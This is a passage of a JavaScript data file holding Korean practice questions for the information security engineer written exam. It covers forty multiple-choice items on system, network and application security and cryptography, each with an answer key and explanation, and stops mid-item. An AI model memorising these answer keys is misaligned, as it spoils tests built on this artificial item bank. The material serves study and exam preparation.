// infosec_exam_data.js
// SQLite DB(archive.db)에서 자동 생성된 최신 데이터셋
// 필기 200문항·요약 158선 | 실기 100문항·요약 95선 | ISMS-P 30문항
// (CPPG 문항·요약은 암호화되어 cppg_questions.enc.js 로만 배포됩니다.)

window.INFOSEC_WRITTEN_DATA = {
  "title": "2026 이기적 정보보안기사 (필기) 200제 & 내용별 심층요약·용어사전 158선",
  "description": "2026 이기적 정보보안기사 필기+실기 올인원 편제 기준 1~4회 모의고사(각 50제) 총 200문항 및 내용별 심층 요약 50선 + 필수 핵심 용어사전 108선",
  "questions": [
    {
      "id": "written_r1_q1",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 파일 시스템에서 파일에 설정된 특수 권한 비트 중 SetUID 비트가 부여된 파일을 검색하기 위한 find 명령어로 가장 올바른 것은?",
      "choices": [
        "find / -perm -0400 -type f",
        "find / -perm -2000 -type f",
        "find / -perm -1000 -type f",
        "find / -perm -4000 -type f",
        "find / -perm -7777 -type f"
      ],
      "answer": 4,
      "explanation": "SetUID 비트는 8진수 4000입니다. 'find / -perm -4000 -type f' 명령을 통해 소유자 권한으로 실행되는 파일을 전수 식별할 수 있습니다. (2000: SetGID, 1000: Sticky bit)"
    },
    {
      "id": "written_r1_q2",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "스택이나 힙과 같은 데이터 저장 영역에서 악성 셸코드가 실행되는 것을 하드웨어(CPU) 및 OS 차원에서 차단하는 메모리 보호 기법은?",
      "choices": [
        "ASLR (주소 공간 배치 무작위화)",
        "SafeSEH (구조적 예외 처리 보호)",
        "Shadow Stack (그림자 스택)",
        "Stack Canary (스택 카나리)",
        "DEP / NX (실행 방지)"
      ],
      "answer": 5,
      "explanation": "DEP/NX(Data Execution Prevention)는 데이터 영역(Stack/Heap)에 실행(Execute) 권한을 제거하여 셸코드 실행을 원천 차단합니다. ASLR은 메모리 주소를 난수화하는 기술입니다."
    },
    {
      "id": "written_r1_q3",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 PAM(Pluggable Authentication Modules) 제어 플래그 중, 인증 실패 시 즉시 실패를 반환하지 않고 나머지 모듈을 계속 실행한 후 최종적으로 실패를 반환하는 플래그는?",
      "choices": [
        "required",
        "sufficient",
        "include",
        "requisite",
        "optional"
      ],
      "answer": 1,
      "explanation": "required 플래그는 실패하더라도 스택의 나머지 모듈을 계속 수행하지만 최종 결과는 실패로 반환합니다. requisite는 실패 즉시 중단하고 실패를 반환합니다."
    },
    {
      "id": "written_r1_q4",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 시스템 로그 파일 중 바이너리 형태로 기록되어 lastlog 명령어를 통해서만 각 계정별 마지막 로그인 일시와 출발지 IP를 확인할 수 있는 파일은?",
      "choices": [
        "/var/log/utmp",
        "/var/log/btmp",
        "/var/log/lastlog",
        "/var/log/wtmp",
        "/var/log/secure"
      ],
      "answer": 3,
      "explanation": "/var/log/lastlog는 계정별 최근 접속 기록을 저장하며 lastlog 명령어로 조회합니다. wtmp는 전체 로그인/로그아웃 이력(last), utmp는 현재 접속자(who), btmp는 로그인 실패(lastb)입니다."
    },
    {
      "id": "written_r1_q5",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 아키텍처에서 모든 객체에 대한 접근 제어 결정을 내리고 감사 메시지를 생성하는 커널 모드 핵심 보안 컴포넌트는?",
      "choices": [
        "Active Directory",
        "SRM (Security Reference Monitor)",
        "Winlogon",
        "SAM (Security Accounts Manager)",
        "LSA (Local Security Authority)"
      ],
      "answer": 2,
      "explanation": "SRM(보안 참조 모니터)은 커널 모드에서 실행되며 사용자 토큰과 대상 객체의 DACL/SACL을 비교하여 접근 승인 여부를 결정하고 보안 감사 로그를 남깁니다."
    },
    {
      "id": "written_r1_q6",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스에서 파일의 무결성을 주기적으로 검증하기 위해 해시값 데이터베이스를 구축하고 비교하는 호스트 기반 침입탐지 도구(HIDS)는?",
      "choices": [
        "Snort",
        "Tripwire",
        "ClamAV",
        "Tcpdump",
        "Chkrootkit"
      ],
      "answer": 2,
      "explanation": "Tripwire는 시스템 주요 파일들의 MD5/SHA 해시값을 사전에 DB로 생성해 두고, 변경 여부를 주기적으로 대조하여 변조를 탐지하는 무결성 검증 도구입니다."
    },
    {
      "id": "written_r1_q7",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "유닉스/리눅스 시스템에서 일반 사용자가 생성하는 디렉토리와 파일의 기본 권한을 750(rwxr-x---), 640(rw-r-----)으로 생성되도록 설정하는 umask 값은?",
      "choices": [
        "022",
        "077",
        "027",
        "002",
        "037"
      ],
      "answer": 3,
      "explanation": "디렉토리 기본 권한 777에서 027을 빼면 750, 파일 기본 권한 666에서 027을 빼면(실행권한 제외) 640이 됩니다. 따라서 권장 보안 umask는 027입니다."
    },
    {
      "id": "written_r1_q8",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 레지스트리 경로 중 시스템 부팅 시 자동으로 실행되도록 악성코드가 가장 흔하게 등록하는 자동 실행 키 경로는?",
      "choices": [
        "HKCR\\CLSID\\InprocServer32",
        "HKCU\\Control Panel\\Desktop",
        "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKLM\\System\\CurrentControlSet\\Services\\EventLog",
        "HKLM\\SAM\\SAM\\Domains\\Account"
      ],
      "answer": 3,
      "explanation": "윈도우 부팅 시 자동 실행을 위해 HKLM 및 HKCU의 \\Software\\Microsoft\\Windows\\CurrentVersion\\Run 또는 RunOnce 키에 악성 실행 경로를 등록합니다."
    },
    {
      "id": "written_r1_q9",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "프로세스가 파일이나 디렉토리 등의 자원을 점검하는 시점(Time of Check)과 실제 사용하는 시점(Time of Use) 사이의 시간차를 노려 공격하는 취약점은?",
      "choices": [
        "Heap Spraying",
        "Format String Attack",
        "Return-to-libc (RTL)",
        "Race Condition (TOCTOU)",
        "Stack Pivoting"
      ],
      "answer": 4,
      "explanation": "TOCTOU(Time of Check to Time of Use) 경쟁 조건(Race Condition) 취약점은 자원 접근 권한 확인과 실제 작업 수행 사이의 간극을 이용해 심볼릭 링크 등을 바꿔치기하는 공격입니다."
    },
    {
      "id": "written_r1_q10",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 /etc/shadow 파일의 두 번째 필드에서 암호화 알고리즘 식별자가 '$6$'으로 시작할 때 사용된 단방향 해시 알고리즘은?",
      "choices": [
        "Blowfish",
        "SHA-512",
        "MD5",
        "SHA-256",
        "DES"
      ],
      "answer": 2,
      "explanation": "shadow 파일의 알고리즘 식별자는 $1=MD5, $2a=Blowfish, $5=SHA-256, $6=SHA-512입니다."
    },
    {
      "id": "written_r1_q11",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "TCP 3-Way Handshake 과정에서 대량의 SYN 패킷을 전송하고 SYN/ACK에 대해 ACK를 보내지 않아 서버의 백로그 큐(Backlog Queue)를 고갈시키는 공격은?",
      "choices": [
        "TCP SYN Flooding",
        "Ping of Death",
        "TearDrop",
        "Smurf Attack",
        "Land Attack"
      ],
      "answer": 1,
      "explanation": "TCP SYN Flooding은 공격자가 반가용(Half-Open) 상태를 유지시켜 서버의 백로그 큐를 채워 정상 접속을 불능으로 만드는 L4 DoS 공격입니다. SYN Cookie 기법 등으로 방어합니다."
    },
    {
      "id": "written_r1_q12",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IPSec 프로토콜에 대한 설명 중 가장 옳지 않은 것은?",
      "choices": [
        "전송 모드(Transport Mode)는 원본 IP 헤더 뒤의 페이로드만 보호한다.",
        "ESP(Encapsulating Security Payload)는 암호화를 통한 기밀성, 무결성, 인증을 모두 제공할 수 있다.",
        "AH(Authentication Header)는 데이터의 무결성과 송신처 인증을 제공한다.",
        "터널 모드(Tunnel Mode)는 원본 패킷 전체를 캡슐화하고 새로운 외부 IP 헤더를 추가한다.",
        "AH 프로토콜은 NAT 환경에서 주소가 변환되어도 무결성 검증에 아무런 문제가 없다."
      ],
      "answer": 5,
      "explanation": "AH는 IP 헤더의 불변 필드까지 포함하여 ICV(무결성 체크값)를 계산하므로 IP 주소가 변경되는 NAT를 거치면 무결성 검증에 실패합니다. 따라서 NAT 환경에서는 ESP와 NAT-Traversal을 사용합니다."
    },
    {
      "id": "written_r1_q13",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "Snort IDS 규칙 설정에서 외부에서 웹 서버(80 포트)로 인입되는 패킷 중 '/admin' 문자열을 대소문자 구분 없이 탐지하기 위한 옵션 조합으로 올바른 것은?",
      "choices": [
        "alert tcp any any -> 192.168.1.10 80 (msg:\"Admin Access\"; content:\"/admin\"; nocase; sid:10001;)",
        "drop udp any any -> 192.168.1.10 80 (msg:\"Admin Access\"; regex:\"/admin\";)",
        "log ip any any <> 192.168.1.10 80 (msg:\"Admin Access\"; string:\"/admin\";)",
        "alert tcp 192.168.1.10 80 -> any any (msg:\"Admin Access\"; payload:\"/admin\";)",
        "pass tcp any any -> 192.168.1.10 80 (msg:\"Admin Access\"; offset:0;)"
      ],
      "answer": 1,
      "explanation": "Snort 룰은 헤더(액션, 프로토콜, IP/포트)와 바디의 msg, content, nocase(대소문자 무시), sid(고유식별자) 등으로 구성됩니다."
    },
    {
      "id": "written_r1_q14",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "출발지 IP 주소와 목적지 IP 주소를 희생자의 IP 주소로 동일하게 조작하여 전송함으로써 시스템이 자기 자신에게 응답하느라 루프에 빠지게 하는 공격은?",
      "choices": [
        "Land Attack",
        "Fraggle",
        "Smurf Attack",
        "Bonk",
        "TearDrop"
      ],
      "answer": 1,
      "explanation": "Land Attack은 송신자 IP와 수신자 IP를 동일한 희생자 IP로 위조하여 패킷을 보냄으로써 시스템 리소스를 고갈시키는 공격입니다."
    },
    {
      "id": "written_r1_q15",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "TCP 스텔스 스캔(Stealth Scan) 중 포트가 열려 있을 때는 응답이 없고, 닫혀 있을 때만 대상 서버로부터 RST/ACK 패킷이 회신되는 스캔 기법의 조합은?",
      "choices": [
        "UDP 스캔 (비연결형)",
        "TCP SYN(Half-Open) 스캔",
        "FIN·Null·Xmas 스캔",
        "TCP Connect 스캔",
        "ACK 스캔 (방화벽 룰 탐지)"
      ],
      "answer": 3,
      "explanation": "FIN, Null, Xmas 스캔은 RFC 793 규약에 따라 열린 포트는 비정상 패킷을 무시(Drop)하여 무응답이고, 닫힌 포트는 RST/ACK를 응답하는 특성을 이용합니다."
    },
    {
      "id": "written_r1_q16",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "로컬 네트워크(LAN) 상에서 IP 주소와 MAC 주소 간의 바인딩 테이블을 위조하여 패킷을 가로채는 공격(ARP Spoofing)에 대한 가장 효과적인 대응 방안은?",
      "choices": [
        "DNSSEC 적용",
        "정적 ARP 테이블 설정",
        "방화벽 도입",
        "NAT 설정",
        "라우터 Hop 수 증가"
      ],
      "answer": 2,
      "explanation": "ARP는 무인증 프로토콜이므로 공격자의 위조 ARP Reply를 막기 위해서는 게이트웨이 및 주요 서버의 MAC 주소를 정적(Static, arp -s)으로 고정하는 것이 근본적인 대응책입니다."
    },
    {
      "id": "written_r1_q17",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IP 단편화(Fragmentation) 재조합 과정에서 Fragment Offset 값을 비정상적으로 겹치게 조작하여 수신 시스템의 OS 크래시를 유발하는 DoS 공격은?",
      "choices": [
        "Smurf",
        "Slowloris",
        "TearDrop",
        "Ping of Death",
        "Land Attack"
      ],
      "answer": 3,
      "explanation": "TearDrop 공격은 IP 헤더의 오프셋(Offset) 값을 중첩되도록 조작하여 수신 시스템이 패킷 재조합 시 메모리 참조 오류로 다운되게 만듭니다."
    },
    {
      "id": "written_r1_q18",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "HTTP 헤더의 끝을 알리는 개행문자(\\r\\n\\r\\n)를 완성하지 않고 불완전한 헤더를 주기적으로 찔끔 전송하여 웹 서버의 연결 커넥션을 장시간 고갈시키는 공격은?",
      "choices": [
        "Hulk DoS (대량 GET 요청)",
        "Slow HTTP Read DoS (수신 지연)",
        "HTTP GET Flooding (대량 요청 폭주)",
        "Slowloris (헤더 미완성 전송)",
        "RUDY (본문 지연 전송)"
      ],
      "answer": 4,
      "explanation": "Slowloris(Slow HTTP Header DoS)는 HTTP 요청 헤더의 끝을 닫지 않고 일정 시간마다 불필요한 헤더 라인을 추가 전송하여 연결을 독점하는 L7 저대역폭 공격입니다."
    },
    {
      "id": "written_r1_q19",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "무선 LAN 보안 프로토콜 중 사전 대입 공격(Dictionary Attack)과 오프라인 공격을 방어하기 위해 SAE(Simultaneous Authentication of Equals) 핸드셰이크를 도입한 최신 표준은?",
      "choices": [
        "WPA-TKIP",
        "WPA3",
        "WPA2-PSK",
        "LEAP",
        "WEP"
      ],
      "answer": 2,
      "explanation": "WPA3는 기존 WPA2의 4-Way 핸드셰이크 취약점(KRACK 등)을 개선하여 Dragonfly 키 교환 기반의 동등 동시 인증(SAE) 핸드셰이크를 채택해 오프라인 사전 공격을 방어합니다."
    },
    {
      "id": "written_r1_q20",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "DNS 쿼리에 대한 위·변조를 방지하고 DNS 응답의 송신처 인증 및 무결성을 보장하기 위해 전자서명 기술을 적용한 확장 표준은?",
      "choices": [
        "DNSSEC",
        "DoT (DNS over TLS)",
        "DoH (DNS over HTTPS)",
        "DKIM",
        "BGPsec"
      ],
      "answer": 1,
      "explanation": "DNSSEC(DNS Security Extensions)은 공개키 암호화 전자서명을 DNS 레코드(RRSIG, DNSKEY 등)에 부여하여 캐시 포이즈닝 및 DNS 스푸핑을 방지합니다."
    },
    {
      "id": "written_r1_q21",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 애플리케이션에서 사용자의 입력값을 검증하지 않고 SQL 쿼리문에 직접 결합할 때 발생하는 SQL 인젝션(Injection)의 가장 근본적인 시큐어코딩 방어 대책은?",
      "choices": [
        "웹 방화벽(WAF)에만 단독 의존",
        "GET 대신 POST 메소드를 사용",
        "파라미터화된 쿼리와 바인딩 사용",
        "에러 메시지를 상세히 출력해 원인 파악",
        "정규표현식으로 특수문자를 모두 제거"
      ],
      "answer": 3,
      "explanation": "SQL 인젝션 방어의 최우선 안전수칙은 정적 컴파일된 PreparedStatement를 사용하여 사용자 입력을 단순 데이터 리터럴(Parameter)로만 처리하는 것입니다."
    },
    {
      "id": "written_r1_q22",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "공격자가 악성 스크립트를 게시판 등에 영구 저장하여, 해당 게시물을 열람하는 다수의 불특정 피해자 브라우저에서 스크립트가 실행되도록 하는 취약점은?",
      "choices": [
        "CSRF",
        "Reflected XSS",
        "Clickjacking",
        "Stored XSS",
        "DOM-based XSS"
      ],
      "answer": 4,
      "explanation": "Stored XSS는 악성 스크립트가 데이터베이스에 저장되어 게시물을 조회하는 모든 사용자의 브라우저에서 세션 쿠키 탈취 등을 수행하는 공격입니다."
    },
    {
      "id": "written_r1_q23",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 브라우저의 자바스크립트(document.cookie)를 통한 세션 쿠키 탈취(XSS)를 원천적으로 방지하기 위해 설정하는 HTTP 쿠키 보안 플래그는?",
      "choices": [
        "Secure",
        "Path=/admin",
        "SameSite=Strict",
        "HttpOnly",
        "Domain=.test.com"
      ],
      "answer": 4,
      "explanation": "HttpOnly 플래그가 설정된 쿠키는 브라우저 스크립트(document.cookie)를 통한 접근이 차단되어 XSS 공격 시 세션 탈취를 효과적으로 예방합니다. (Secure는 HTTPS 통신만 허용)"
    },
    {
      "id": "written_r1_q24",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "로그인된 사용자의 브라우저를 유도하여 사용자의 권한으로 공격자가 의도한 비정상적인 HTTP 요청(패스워드 변경, 글쓰기 등)을 서버로 전송시키는 공격은?",
      "choices": [
        "XSS",
        "Directory Traversal",
        "SSRF",
        "CSRF",
        "File Inclusion"
      ],
      "answer": 4,
      "explanation": "CSRF는 인증된 사용자의 권한을 도용하여 악의적인 요청을 수행하게 하는 공격으로, CSRF 토큰 검증이나 SameSite 쿠키 속성으로 방어합니다."
    },
    {
      "id": "written_r1_q25",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "공격자가 웹 애플리케이션 취약점을 이용해 웹 서버가 내부 인트라넷 시스템(메타데이터 API, 내부 DB 등)으로 비인가 HTTP 요청을 전송하도록 강제하는 서버사이드 취약점은?",
      "choices": [
        "SSRF",
        "SSTI",
        "CSRF",
        "Insecure Deserialization",
        "XXE"
      ],
      "answer": 1,
      "explanation": "SSRF는 서버가 외부 자원을 fetch하는 기능에서 내부 비인가 IP(127.0.0.1, 169.254.169.254 등)로의 접근을 허용할 때 발생합니다."
    },
    {
      "id": "written_r1_q26",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 파일 업로드 취약점을 방어하기 위한 시큐어코딩 조치로 가장 적절하지 않은 것은?",
      "choices": [
        "업로드 경로를 웹 루트(Web Root) 외부의 독립된 디렉토리로 격리한다.",
        "파일명을 원본 그대로 저장하여 사용자가 쉽게 식별할 수 있도록 한다.",
        "업로드 디렉토리의 웹 서버 실행(Execute) 권한을 제거한다.",
        "업로드 파일의 확장자를 안전한 화이트리스트(Whitelist) 방식으로 엄격히 제한한다.",
        "MIME-Type 검증과 파일 시그니처(Magic Number) 검증을 병행한다."
      ],
      "answer": 2,
      "explanation": "업로드된 파일은 웹셸 실행 및 경로 조작을 막기 위해 파일명을 난수(UUID 등)로 변경하고 확장자를 강제 분리해야 합니다. 원본 파일명을 그대로 사용하는 것은 취약합니다."
    },
    {
      "id": "written_r1_q27",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "이메일 보안 프로토콜 중 메일 송신 서버의 도메인 DNS에 개인키로 서명된 헤더를 검증할 수 있는 공개키를 등록하여 메일 위·변조를 검증하는 기술은?",
      "choices": [
        "S/MIME",
        "PGP",
        "DKIM",
        "SPF",
        "DMARC"
      ],
      "answer": 3,
      "explanation": "DKIM은 송신 메일 헤더에 디지털 서명을 첨부하고, 수신자는 송신자 도메인의 DNS에 공개된 TXT 레코드 공개키로 이를 검증하여 메일 위조를 탐지합니다."
    },
    {
      "id": "written_r1_q28",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "브라우저에게 해당 웹사이트는 오직 HTTPS 통신만을 사용해야 함을 강제하여 SSL Stripping 공격을 방지하는 HTTP 응답 헤더는?",
      "choices": [
        "X-Content-Type-Options",
        "X-Frame-Options",
        "Access-Control-Allow-Origin",
        "Strict-Transport-Security (HSTS)",
        "Content-Security-Policy (CSP)"
      ],
      "answer": 4,
      "explanation": "HSTS 헤더는 브라우저가 첫 연결 이후 무조건 암호화된 HTTPS 연결만을 시도하도록 강제하여 평문 다운그레이드 공격을 차단합니다."
    },
    {
      "id": "written_r1_q29",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "XML 파서가 외부 엔티티(External Entity)를 참조하도록 구성되었을 때 로컬 파일 유출이나 DoS(Billion Laughs)를 유발하는 취약점은?",
      "choices": [
        "XPATH Injection",
        "Buffer Overflow",
        "XXE",
        "Format String",
        "LDAP Injection"
      ],
      "answer": 3,
      "explanation": "XXE 공격은 XML 문서 내 외부 DTD 엔티티 선언을 악용하여 시스템 내부 파일(/etc/passwd 등)을 탈취하거나 내부 포트 스캔을 수행하는 공격입니다."
    },
    {
      "id": "written_r1_q30",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "데이터베이스 암호화 방식 중 DBMS 커널에 독립된 플러그인을 탑재하여 SQL문 수정 없이 데이터 암·복호화를 수행하는 방식은?",
      "choices": [
        "API 방식",
        "TDE (Transparent Data Encryption) 방식",
        "하이브리드 방식",
        "Plug-In 방식",
        "File 암호화"
      ],
      "answer": 4,
      "explanation": "Plug-In 방식은 DB 엔진 내부 모듈로 연동되어 애플리케이션 코드 수정이 거의 없으며 DBMS 엔진 성능을 활용합니다. TDE는 테이블스페이스 전체를 투명하게 파일 레벨에서 암호화합니다."
    },
    {
      "id": "written_r1_q31",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "블록 암호화 알고리즘의 운영 모드 중 동일한 평문 블록이 항상 동일한 암호문 블록을 생성하므로 기밀성이 낮아 일반 데이터 암호화에 권장되지 않는 모드는?",
      "choices": [
        "CFB (Cipher Feedback) 모드",
        "ECB (Electronic Codebook) 모드",
        "CBC (Cipher Block Chaining) 모드",
        "OFB (Output Feedback) 모드",
        "CTR (Counter) 모드"
      ],
      "answer": 2,
      "explanation": "ECB 모드는 초기화 벡터(IV) 없이 각 블록을 독립적으로 암호화하므로 패턴이 그대로 노출되어 현대 암호에서 사용을 금지합니다."
    },
    {
      "id": "written_r1_q32",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "다중 보안 레벨 환경에서 군사적 기밀성을 보장하기 위해 고안된 모델로, 'No Read Up (단순 보안 속성)'과 'No Write Down (*-속성)'을 정의한 접근통제 모델은?",
      "choices": [
        "비바(Biba) 무결성 모델",
        "만리장성 (Chinese Wall) 모델",
        "RBAC (역할 기반 접근통제) 모델",
        "클락-윌슨 (Clark-Wilson) 모델",
        "벨-라파둘라(BLP) 모델"
      ],
      "answer": 5,
      "explanation": "BLP 모델은 기밀성을 최우선으로 하여 상위 보안 레벨의 문서를 읽을 수 없고(No Read Up), 하위 보안 레벨로 기밀을 기록할 수 없습니다(No Write Down)."
    },
    {
      "id": "written_r1_q33",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "PKI 환경에서 인증서 폐지 목록(CRL) 다운로드에 따른 네트워크 대역폭 낭비와 갱신 지연 문제를 해결하기 위해, 인증서 폐지 여부를 실시간으로 조회하는 프로토콜은?",
      "choices": [
        "SCEP",
        "EST",
        "LDAP",
        "CMP",
        "OCSP"
      ],
      "answer": 5,
      "explanation": "OCSP는 클라이언트가 인증서 시리얼 넘버를 질의하면 실시간으로 해당 인증서의 유효/폐지 여부를 응답하는 경량 프로토콜입니다."
    },
    {
      "id": "written_r1_q34",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "사용자의 역할(Role)에 따라 권한을 부여하고, 사용자가 조직 내 직무 변경 시 역할만 재할당함으로써 최소 권한 원칙과 직무 분리를 효율적으로 달성하는 접근통제 방식은?",
      "choices": [
        "DAC (임의적 접근통제)",
        "RBAC (역할기반 접근통제)",
        "Rule-based Access Control",
        "MAC (강제적 접근통제)",
        "ABAC (속성기반 접근통제)"
      ],
      "answer": 2,
      "explanation": "RBAC(Role-Based Access Control)는 역할에 권한을 매핑하고 사용자에게 역할을 부여하여 관리가 용이하며 엔터프라이즈 환경에서 널리 쓰입니다."
    },
    {
      "id": "written_r1_q35",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "암호학적 일방향 해시 함수가 만족해야 하는 보안 특성 중, 주어진 해시값 h에 대해 H(m) = h를 만족하는 메시지 m을 찾는 것이 계산상 불가능해야 한다는 특성은?",
      "choices": [
        "눈사태 효과 (Avalanche Effect)",
        "제1 역상 저항성 (Preimage Resistance)",
        "제2 역상 저항성 (Second Preimage Resistance)",
        "충돌 저항성 (Collision Resistance)",
        "비가역성"
      ],
      "answer": 2,
      "explanation": "제1 역상 저항성은 주어진 해시값으로부터 원래의 원본 메시지를 역산할 수 없어야 함을 의미합니다. (제2 역상은 특정 메시지와 같은 해시값을 갖는 다른 메시지를 찾기 어려운 성질)"
    },
    {
      "id": "written_r1_q36",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "한국인터넷진흥원(KISA)이 개발한 128비트 블록 암호화 알고리즘으로, Feistel 구조를 가지며 16라운드로 구성된 국가 표준 대칭키 암호는?",
      "choices": [
        "SEED",
        "ARIA",
        "HIGHT",
        "DES",
        "LEA"
      ],
      "answer": 1,
      "explanation": "SEED는 128비트 블록/128비트 키의 Feistel 구조 표준 암호입니다. ARIA는 국가정보원이 개발한 SPN 구조 암호입니다."
    },
    {
      "id": "written_r1_q37",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "송신자가 대칭키(세션키)로 메시지를 암호화하고, 그 세션키를 수신자의 공개키로 암호화하여 메시지와 함께 전달함으로써 대용량 기밀성과 키 분배를 동시에 해결하는 기술은?",
      "choices": [
        "디지털 서명",
        "은닉 서명",
        "전자봉투",
        "영지식 증명",
        "블라인드 서명"
      ],
      "answer": 3,
      "explanation": "전자봉투(Digital Envelope)는 공개키의 느린 연산 속도와 대칭키의 키 배송 문제를 결합하여 세션키를 비대칭키로 암호화해 전달하는 하이브리드 암호화 기술입니다."
    },
    {
      "id": "written_r1_q38",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "데이터의 무결성을 최우선으로 하여 부적격자에 의한 데이터 수정 방지 및 직무 분리를 보장하는 모델로, 'No Read Down'과 'No Write Up' 원칙을 적용한 모델은?",
      "choices": [
        "접근제어 행렬",
        "클락-윌슨 모델",
        "디피-헬만 모델",
        "비바 (Biba) 모델",
        "벨-라파둘라 (BLP) 모델"
      ],
      "answer": 4,
      "explanation": "Biba 모델은 무결성 보호 모델로서 하위 무결성 레벨의 데이터를 읽을 수 없고(No Read Down), 상위 무결성 레벨로 쓸 수 없습니다(No Write Up)."
    },
    {
      "id": "written_r1_q39",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "사용자 인증 요소 중 지식 기반(Knowledge), 소유 기반(Possession), 생체 기반(Inherence)의 3대 요인 중 서로 다른 2개 이상의 요소를 조합하는 인증 방식은?",
      "choices": [
        "Kerberos (티켓 기반 인증)",
        "SSO (Single Sign-On)",
        "OAuth 2.0 (인가 프레임워크)",
        "OpenID Connect (신원 연동)",
        "MFA (다중 요소 인증)"
      ],
      "answer": 5,
      "explanation": "MFA(다중 요소 인증)는 알고 있는 것(PW), 가지고 있는 것(OTP/스마트폰), 고유한 것(지문/홍채) 중 2가지 이상의 서로 다른 팩터를 결합해 인증합니다."
    },
    {
      "id": "written_r1_q40",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
